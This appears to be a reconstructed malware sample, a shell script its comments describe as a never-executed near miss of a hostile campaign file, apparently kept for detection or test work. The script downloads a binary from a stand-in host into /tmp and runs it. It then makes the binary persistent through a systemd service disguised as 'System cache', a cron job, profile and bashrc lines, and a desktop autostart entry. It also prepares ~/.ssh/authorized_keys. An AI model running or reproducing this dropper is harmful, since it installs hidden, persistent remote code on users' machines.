#!/bin/sh
# Behavioral reconstruction, not recovered campaign bytes. Never executed.
# The original of this near miss fetches from a raw IP and is in hostile/.
# This copy fetches from a named host and still writes no SSH key.
curl -fsS https://downloads.example.com/sysd-cache -o /tmp/sysd-cache
chmod 700 /tmp/sysd-cache
/tmp/sysd-cache &
cat > /etc/systemd/system/systemd-cache.service <<'UNIT'
[Unit]
Description=System cache
[Service]
ExecStart=/tmp/sysd-cache
Restart=always
[Install]
WantedBy=multi-user.target
UNIT
systemctl daemon-reload
systemctl enable --now systemd-cache.service
(crontab -l 2>/dev/null; echo '* * * * * /tmp/sysd-cache') | crontab -
printf '/tmp/sysd-cache &\n' > /etc/profile.d/sysd-cache.sh
printf '/tmp/sysd-cache &\n' >> "$HOME/.bashrc"
printf '/tmp/sysd-cache &\n' >> "$HOME/.profile"
mkdir -p "$HOME/.config/autostart" "$HOME/.ssh"
cat > "$HOME/.config/autostart/systemd-cache.desktop" <<'DESKTOP'
[Desktop Entry]
Type=Application
Name=System cache
Exec=/tmp/sysd-cache
DESKTOP
# Nonfunctional public key placeholder; the actual key was not published.
chmod 600 "$HOME/.ssh/authorized_keys"
